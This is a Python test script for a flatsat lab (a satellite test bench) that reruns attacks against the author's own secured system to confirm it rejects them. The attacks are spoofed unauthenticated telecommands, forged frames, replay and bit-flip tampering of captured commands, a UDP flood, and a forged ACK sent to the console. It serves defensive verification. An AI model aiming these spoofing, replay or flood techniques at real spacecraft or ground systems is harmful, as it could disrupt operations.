#!/usr/bin/env python3
"""attack_test.py - Phase 5 re-test: run the Phase 4 attacks against the secured flatsat.

Run on the rogue host (Kali, 10.0.0.249), against YOUR OWN flatsat only.
It never has the key, just like a real attacker.

usage:
  python3 attack_test.py <pi-ip> spoof  [N]           unsigned Phase 3 NOOPs (the old attack)
  python3 attack_test.py <pi-ip> forge  [N]           secured-looking frames with a wrong key
  python3 attack_test.py <pi-ip> replay <hex> [N]     resend a real captured command N times
  python3 attack_test.py <pi-ip> tamper <hex>         flip one bit in a real command, send it
  python3 attack_test.py <pi-ip> flood  [N] [SECS]    the Phase 4 flood (default 1000 pkt / 10 s)
  python3 attack_test.py <pi-ip> fake-ack <laptop-ip> send a forged ACK to the console
  python3 attack_test.py <pi-ip> all <hex>            spoof, forge, replay, tamper, flood in a row

<hex> is one real TX packet copied from the console_secure.py TX line
(spaces are fine), e.g. "18 64 c0 05 00 19 01 ...". In a real attack this
would be sniffed off the air; here you copy it so the replay is exact.

Expected result on the secured flatsat (docker logs / flatsat window):
  spoof    -> REJECTED NO_AUTH     (every packet)
  forge    -> REJECTED BAD_TAG
  replay   -> REJECTED REPLAY
  tamper   -> REJECTED BAD_TAG
  flood    -> REJECTED NO_AUTH x N, Sat cmds does not move
  fake-ack -> console shows "??? FORGED ACK dropped"
Then send `hk` from the console: auth_rej / replay_rej should match what was sent.

Needs only the Python standard library (no key, no cryptography package).
"""
import json
import os
import socket
import struct
import sys
import time

TC_PORT = 5006
TM_PORT = 5005
APID = 0x064
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)


def plain_noop(seq):
    """Exactly what Phase 3/4 sent: 7-byte NOOP, no auth."""
    word1 = (1 << 12) | APID
    word2 = (0b11 << 14) | (seq & 0x3FFF)
    return struct.pack(">HHH", word1, word2, 0) + b"\x01"


def forged_frame(seq):
    """Right layout and size, sec-header flag set, but random 'tag' (no key)."""
    counter = int(time.time() * 1000) + 10**9        # a counter far in the future
    sec = struct.pack(">BQ", 1, counter)
    body = os.urandom(1) + os.urandom(16)            # fake ciphertext + fake tag
    word1 = (1 << 12) | (1 << 11) | APID
    word2 = (0b11 << 14) | (seq & 0x3FFF)
    return struct.pack(">HHH", word1, word2, len(sec) + len(body) - 1) + sec + body


def parse_hex(text):
    pkt = bytes.fromhex(text.replace(" ", "").replace(":", ""))
    if len(pkt) < 32:
        sys.exit(f"that packet is {len(pkt)} bytes; copy the full TX hex from console_secure.py")
    return pkt


def blast(target, packets, label, secs=0.0):
    gap = secs / len(packets) if secs else 0.02
    t0 = time.time()
    for p in packets:
        sock.sendto(p, target)
        if gap:
            time.sleep(gap)
    dt = time.time() - t0
    print(f"[{label}] sent {len(packets)} packet(s) of {len(packets[0])} B "
          f"in {dt:.1f}s -> {target[0]}:{target[1]}")
    return len(packets)


def run(argv):
    if len(argv) < 3:
        sys.exit(__doc__.split("usage:")[1].split("<hex> is")[0])
    target = (argv[1], TC_PORT)
    mode = argv[2]
    rest = argv[3:]
    print(f"attack_test.py - target flatsat {target[0]} (your own lab only)")

    if mode == "spoof":
        n = int(rest[0]) if rest else 20
        blast(target, [plain_noop(i) for i in range(n)], "spoof")
    elif mode == "forge":
        n = int(rest[0]) if rest else 20
        blast(target, [forged_frame(i) for i in range(n)], "forge")
    elif mode == "replay":
        if not rest:
            sys.exit("replay needs the hex of a real command")
        pkt = parse_hex(rest[0])
        n = int(rest[1]) if len(rest) > 1 else 5
        blast(target, [pkt] * n, "replay")
    elif mode == "tamper":
        if not rest:
            sys.exit("tamper needs the hex of a real command")
        pkt = bytearray(parse_hex(rest[0]))
        pkt[15] ^= 0x01                                # flip a bit in the encrypted command
        blast(target, [bytes(pkt)], "tamper")
    elif mode == "flood":
        n = int(rest[0]) if rest else 1000
        secs = float(rest[1]) if len(rest) > 1 else 10.0
        blast(target, [plain_noop(i) for i in range(n)], "flood", secs)
    elif mode == "fake-ack":
        if not rest:
            sys.exit("fake-ack needs the laptop ip")
        ack = {"type": "ack", "tc_seq": 9999, "cmd": "SET_MODE SAFE",
               "status": "ACCEPTED", "src": "10.0.0.38"}
        sock.sendto(json.dumps(ack).encode(), (rest[0], TM_PORT))
        print(f"[fake-ack] sent 1 unauthenticated ACK -> {rest[0]}:{TM_PORT}")
    elif mode == "all":
        if not rest:
            sys.exit("all needs the hex of a real command (for replay/tamper)")
        total = 0
        total += blast(target, [plain_noop(i) for i in range(20)], "spoof")
        total += blast(target, [forged_frame(i) for i in range(20)], "forge")
        pkt = parse_hex(rest[0])
        total += blast(target, [pkt] * 5, "replay")
        bad = bytearray(pkt)
        bad[15] ^= 0x01
        total += blast(target, [bytes(bad)], "tamper")
        total += blast(target, [plain_noop(i) for i in range(1000)], "flood", 10.0)
        print(f"[all] {total} attack packets sent. Expect auth_rej +1041 and replay_rej +5 "
              f"in `hk`, and Sat cmds unchanged.")
    else:
        sys.exit(f"unknown mode {mode!r}")


if __name__ == "__main__":
    run(sys.argv)
